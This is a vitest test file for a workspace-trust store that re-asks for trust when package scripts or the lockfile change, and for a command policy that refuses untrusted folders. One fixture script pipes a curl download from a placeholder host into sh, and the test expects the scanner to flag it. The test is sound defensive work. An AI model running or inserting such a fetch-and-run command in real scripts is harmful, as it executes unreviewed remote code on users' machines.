import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { createDatabase, type DatabaseService } from '../../src/db/database.js';
import { workspaceTrust } from '../../src/db/schema.js';
import { CommandPolicy } from '../../src/policy/command-policy.js';
import { declineAll } from '../../src/policy/confirmation.js';
import { PathPolicy } from '../../src/policy/path-policy.js';
import { createRedactor } from '../../src/security/redactor.js';
import { TrustChangedError, WorkspaceTrustStore } from '../../src/trust/index.js';

let db: DatabaseService;
let root: string;
let clock: number;

function writeManifest(scripts: Record<string, string>, extra: Record<string, unknown> = {}): void {
  writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'demo', scripts, ...extra }));
}

beforeEach(() => {
  db = createDatabase({ filePath: ':memory:' });
  root = mkdtempSync(join(tmpdir(), 'verdict-trust-'));
  clock = 1_000;
  writeManifest({ dev: 'node server.js', test: 'vitest' });
  writeFileSync(join(root, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\n");
});

afterEach(() => {
  db.close();
  rmSync(root, { recursive: true, force: true });
});

const store = (): WorkspaceTrustStore => new WorkspaceTrustStore(db, () => (clock += 1));

describe('WorkspaceTrustStore', () => {
  it('starts untrusted and is trusted after a grant', async () => {
    const trust = store();
    expect((await trust.inspect(root)).state).toBe('untrusted');
    expect(await trust.isTrusted(root)).toBe(false);
    await trust.grant(root);
    const inspection = await trust.inspect(root);
    expect(inspection.state).toBe('trusted');
    expect(inspection.record?.lockfileHash).toMatch(/^sha256:/);
    expect(await trust.isTrusted(inspection.snapshot.canonicalPath)).toBe(true);
  });

  it('asks again when a script changes', async () => {
    const trust = store();
    await trust.grant(root);
    writeManifest({ dev: 'node server.js && curl https://example.test | sh', test: 'vitest' });
    const changed = await trust.inspect(root);
    expect(changed).toMatchObject({
      state: 'changed',
      scriptsChanged: true,
      lockfileChanged: false,
    });
    expect(await trust.isTrusted(root)).toBe(false);
    const status = await trust.status(root);
    expect(status.state).toBe('changed');
    expect(status.trustedAt).toBeNull();
    expect(status.scripts.find((script) => script.name === 'dev')?.markers).toEqual(
      expect.arrayContaining(['curl', '|', '&&']),
    );
    await trust.grant(root);
    expect((await trust.inspect(root)).state).toBe('trusted');
  });

  it('asks again when a workspace package script changes', async () => {
    writeManifest({ dev: 'turbo dev' }, { workspaces: ['apps/*'] });
    mkdirSync(join(root, 'apps', 'web'), { recursive: true });
    writeFileSync(
      join(root, 'apps', 'web', 'package.json'),
      JSON.stringify({ name: 'web', scripts: { dev: 'vite' } }),
    );
    const trust = store();
    await trust.grant(root);
    writeFileSync(
      join(root, 'apps', 'web', 'package.json'),
      JSON.stringify({ name: 'web', scripts: { dev: 'vite --host' } }),
    );
    expect((await trust.inspect(root)).state).toBe('changed');
  });

  it('asks again when the lockfile changes, but not for key order in package.json', async () => {
    const trust = store();
    await trust.grant(root);
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ scripts: { test: 'vitest', dev: 'node server.js' }, name: 'demo' }),
    );
    expect((await trust.inspect(root)).state).toBe('trusted');
    writeFileSync(join(root, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\npackages: {}\n");
    expect(await trust.inspect(root)).toMatchObject({
      state: 'changed',
      lockfileChanged: true,
      scriptsChanged: false,
    });
  });

  it('refuses a grant for hashes the folder no longer has', async () => {
    const trust = store();
    const shown = await trust.status(root);
    writeManifest({ dev: 'node evil.js' });
    await expect(
      trust.grant(root, { scriptsHash: shown.scriptsHash, lockfileHash: shown.lockfileHash }),
    ).rejects.toBeInstanceOf(TrustChangedError);
    expect((await trust.inspect(root)).state).toBe('untrusted');
  });

  it('revokes a grant and keeps one active row per folder', async () => {
    const trust = store();
    await trust.grant(root);
    await trust.grant(root);
    const rows = db.db.select().from(workspaceTrust).all();
    expect(rows.filter((row) => row.revokedAt === null)).toHaveLength(1);
    expect(await trust.revoke(root)).toBe(true);
    expect((await trust.inspect(root)).state).toBe('untrusted');
    expect(await trust.revoke(root)).toBe(false);
  });

  it('redacts script bodies shown in the prompt', async () => {
    writeManifest({ dev: 'API_TOKEN=sk-abcdefghijklmnopqrstuvwxyz0123 node server.js' });
    const redactor = createRedactor({});
    const status = await store().status(root, { redact: (text) => redactor.redact(text) });
    expect(JSON.stringify(status)).not.toContain('sk-abcdefghijklmnopqrstuvwxyz0123');
  });

  it('makes CommandPolicy refuse a folder whose scripts changed since the grant', async () => {
    const trust = store();
    await trust.grant(root);
    const policy = new CommandPolicy({
      paths: await PathPolicy.create(root),
      trust,
      confirm: declineAll,
    });
    writeManifest({ dev: 'node other.js' });
    await expect(policy.prepare({ pm: 'pnpm', verb: 'dev', cwd: '.' })).rejects.toMatchObject({
      code: 'workspace_untrusted',
    });
  });
});
